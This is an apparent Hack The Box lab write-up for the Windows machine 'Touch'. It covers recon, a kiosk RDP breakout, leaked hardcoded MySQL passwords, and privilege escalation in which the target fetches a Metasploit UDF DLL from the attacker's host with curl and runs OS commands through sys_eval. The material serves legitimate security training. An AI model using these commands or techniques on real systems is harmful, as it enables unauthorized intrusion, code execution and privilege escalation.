# HTB Write-up: `Touch`

| Field | Details |
|---|---|
| **Machine** | `Touch` |
| **OS** | Windows |
| **Difficulty** | Easy |
| **Release Date** | 3/10/2026 |
| **Creator** | `TheCyberGeek` |
| **Date Completed** | 13/10/2026 |
| **Author** | `Hvc45` |
| **Pwned Achievement** | [Achievement](https://labs.hackthebox.com/achievement/machine/3340269/987)

## Table of Contents

- [HTB Write-up: `Touch`](#htb-write-up-touch)
  - [Table of Contents](#table-of-contents)
  - [1. Summary](#1-summary)
  - [2. Reconnaissance](#2-reconnaissance)
    - [Port Scanning](#port-scanning)
    - [Observations](#observations)
  - [3. Enumeration](#3-enumeration)
    - [3.1 Web Enumeration — Nexion DeviceHub (:8443)](#31-web-enumeration--nexion-devicehub-8443)
    - [3.2 Dashboard — Credential Disclosure](#32-dashboard--credential-disclosure)
  - [4. Initial Foothold](#4-initial-foothold)
    - [4.1 RDP Login as Kiosk Account](#41-rdp-login-as-kiosk-account)
    - [4.2 Kiosk Breakout](#42-kiosk-breakout)
  - [5. Privilege Escalation](#5-privilege-escalation)
    - [5.1 Hardcoded Database Credentials in Source](#51-hardcoded-database-credentials-in-source)
    - [5.2 Leaked MySQL `root` Password](#52-leaked-mysql-root-password)
    - [5.3 MySQL UDF Abuse (`lib_mysqludf_sys`)](#53-mysql-udf-abuse-lib_mysqludf_sys)
  - [6. Attack Chain Overview](#6-attack-chain-overview)
  - [8. Tools \& References](#8-tools--references)
    - [Tools Used](#tools-used)
    - [References](#references)

---

## 1. Summary

`Touch` is an Easy Windows machine centered on a kiosk-style airport device management portal (**Nexion DeviceHub**) and an **HTB Airways** self-service booking kiosk exposed over RDP. The DeviceHub web app leaks its own authentication scheme via client-side HTML, allowing login with the device serial number as the password. The kiosk RDP session can be broken out of through its file dialogs, dropping into a full desktop and `cmd.exe`. From there, hardcoded MySQL credentials are recovered from application source code and a `ProgramData` batch script, giving `root` access to a locally running MySQL service. That MySQL service runs with sufficient privileges to abuse a **User-Defined Function (UDF)** for OS command execution, which is used to read `root.txt` directly from the Administrator's desktop.


## 2. Reconnaissance

### Port Scanning

**Full + targeted scan:**

```bash
nmap -p- -T4 --reason -oA nmap/touch <target-host-IP>
nmap -sC -sV -p <ports> --reason -oA nmap/touch <target-host-IP>
```

**Results:**

```text
PORT     STATE SERVICE       REASON          VERSION
135/tcp  open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
3389/tcp open  ms-wbt-server syn-ack ttl 127 Microsoft Terminal Service
5985/tcp open  http          syn-ack ttl 127 Microsoft HTTPAPI httpd 2.0
8443/tcp open  http          syn-ack ttl 127 Microsoft HTTPAPI httpd 2.0
```

### Observations

Two HTTP-labeled ports appear, but only **8443** serves a real web application — the Nexion DeviceHub management portal. Port **3389** (RDP) hosts a separate kiosk-mode application (**HTB Airways** booking terminal).



## 3. Enumeration

### 3.1 Web Enumeration — Nexion DeviceHub (:8443)

**Login page:**

> 📸 ![Nexion DeviceHub login](img/1.png)

**Directory fuzzing against `/api/`:**

```bash
ffuf -w /usr/share/dirbuster/wordlists/directory-list-2.3-medium.txt:FUZZ \
  -u https://<target-host-IP>:8443/api/FUZZ -recursive -recursive-depth 2
```

`/api/status` (200) and `/api/scan` (405) were identified.

> 📸 ![ffuf results](img/4.png)

**Client-side credential leak:** inspecting the login page's HTML revealed a hidden hint disclosing the authentication scheme — *"The default password is the device serial number included in your DeviceHub packaging."*

> 📸 ![HTML source hint](img/3.png)

The serial number was retrieved from `/api/status` and used as the password, granting access to the management dashboard.

### 3.2 Dashboard — Credential Disclosure

The dashboard exposes the **scanner** and **printer** device credentials behind masked fields with a "show" toggle. Revealing these fields provided a valid Windows username/password for a low-privileged kiosk service account.

> 📸 ![DeviceHub dashboard](img/5.png)



## 4. Initial Foothold

### 4.1 RDP Login as Kiosk Account

Using the credentials recovered from the DeviceHub dashboard, an RDP session was opened to the target. The session lands directly inside the **HTB Airways** self-service booking kiosk application, running in locked-down kiosk mode.

```bash
xfreerdp /v:10.129.60.166 /u:'KioskUser' /p:'<recovered-password>' +clipboard
```

> 📸 ![RDP session — HTB Airways kiosk](img/6.png)

### 4.2 Kiosk Breakout

The kiosk's booking flow exposes native file dialogs (e.g. an "open/save" or document viewer prompt). Using the dialog's address/navigation bar, the underlying file system was reached, breaking out of the restricted kiosk shell into a normal Windows file explorer session.

> 📸 ![Kiosk breakout — file explorer, user flag located](img/7.png)

Navigating to `C:\Users\KioskUser\Desktop` in the breakout file explorer exposed `user.txt`.

**USER FLAG ACQUIRED**


## 5. Privilege Escalation

### 5.1 Hardcoded Database Credentials in Source

Browsing the kiosk application's backend source (`C:\Program Files\HTB Airways\Kiosk\packages\backend\src\database\index.ts`) revealed default MySQL credentials and the path to the live config file:

```ts
const DB_CONFIG_PATH = process.env.DB_CONFIG_PATH || "C:\\ProgramData\\HTB Airways\\db-config.ini";
const defaults = { host: "127.0.0.1", port: 3306, user: "kiosk_app", password: "K!0sk_R3pl1ca#DB", database: "htb_airways" };
```

### 5.2 Leaked MySQL `root` Password

`C:\ProgramData\HTB Airways\db-config.ini` was not readable (`Access is denied`), but a sibling file, `refresh-dates.bat`, was world-readable and contained a hardcoded `root` MySQL invocation:

```bat
@echo off
C:\MySQL\bin\mysql.exe -u root -pHTB@irw4ys_DB!2026 < "C:\ProgramData\HTB Airways\refresh-dates.sql" 2>nul
```

> 📸 ![cmd.exe breakout — reading app source](img/8.png)

This password was used to authenticate directly to the local MySQL instance as `root` (`current_user()` confirmed `root@localhost`).



### 5.3 MySQL UDF Abuse (`lib_mysqludf_sys`)

With `root` on MySQL, the Metasploit `lib_mysqludf_sys_64.dll` was hosted on the attacking machine and pulled onto the target's MySQL plugin directory:

```bash
# Attacker: host the UDF DLL
cp /usr/share/metasploit-framework/data/exploits/mysql/lib_mysqludf_sys_64.dll /tmp/
python3 -m http.server 9000
```

```cmd
:: Target (from the broken-out cmd.exe/mysql client)
cd C:\MySQL\lib\plugin
curl -o ./lib_mysqludf_sys_64.dll http://10.10.14.211:9000/lib_mysqludf_sys_64.dll
```

> 📸 ![Leaked root password & MySQL root login](img/9.png)

A `sys_eval` UDF function was then registered in MySQL and used to execute OS commands in the context of the MySQL service account, which runs with sufficient privileges to access the Administrator's desktop.

```sql
CREATE FUNCTION sys_eval RETURNS STRING SONAME 'lib_mysqludf_sys_64.dll';
SELECT convert(sys_eval('type C:\\Users\\Administrator\\Desktop\\root.txt') using utf8);
```
> 📸 ![Uploading the UDF DLL to the MySQL plugin directory](img/10.png)

**ROOT FLAG ACQUIRED**

## 6. Attack Chain Overview

```mermaid
flowchart 
    A[Nmap Recon] --> B[DeviceHub File Inspectation]
    B --> C[Unauthenticated API Disclosure]
    C --> D[Dashboard: Kiosk Creds Disclosed]
    D --> E[RDP as KioskUser]
    E --> F[Kiosk Breakout to cmd.exe]
    F --> G[USẺ FLAG]
    F --> H[Source Leak: DB Creds]
    H --> I[ProgramData .bat: MySQL root Leak]
    I --> J[MySQL UDF: sys_eval]
    J --> K[ROOT FLAG]
```



<!-- ## 7. Vulnerabilities & Remediation

| # | Vulnerability | Severity | Remediation |
|---|---|---|---|
| 1 | Authentication scheme (serial-as-password) disclosed in client-side HTML | Medium | Never ship auth logic/hints in client-rendered markup; enforce random, rotated device passwords |
| 2 | Device credentials revealable in plaintext via dashboard "show" toggle | High | Mask and server-side gate credential reveal behind re-authentication/audit logging |
| 3 | Kiosk application breakout via native file dialogs | High | Use application/kiosk-mode restrictions (AppLocker, restricted shell, disabled file dialogs) |
| 4 | Hardcoded database credentials in application source and `ProgramData` scripts | Critical | Use a secrets manager / environment-scoped secrets; never commit credentials to source or world-readable scripts |
| 5 | MySQL running with privileges sufficient for UDF-based command execution as a high-privileged account | Critical | Run MySQL as a least-privileged service account, disable `FILE` priv and UDF loading where not required, restrict plugin directory write access |

## 7. Lessons Learned

- **What worked well:**
- **What slowed me down / rabbit holes:**
- **New techniques or tools learned:** Kiosk RDP breakout via file dialogs; MySQL UDF (`lib_mysqludf_sys`) privilege escalation
- **What I would do differently:**

---

--- -->


## 8. Tools & References

### Tools Used

- `nmap`
- `ffuf`
- `xfreerdp`
- `brupsuite`
- `mysql` client
- Metasploit `lib_mysqludf_sys_64.dll`
- `curl` / `python3 http.server`

### References

- [HackTricks — MySQL Pentesting (UDF)](https://book.hacktricks.xyz/network-services-pentesting/pentesting-mysql)
- [GTFOBins](https://gtfobins.github.io/)
- [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings)



> ⚠️ **Disclaimer:** This write-up is for educational purposes only. All activities were performed in the legally authorized Hack The Box lab environment. Do not publish write-ups for **active** machines in violation of HTB's rules.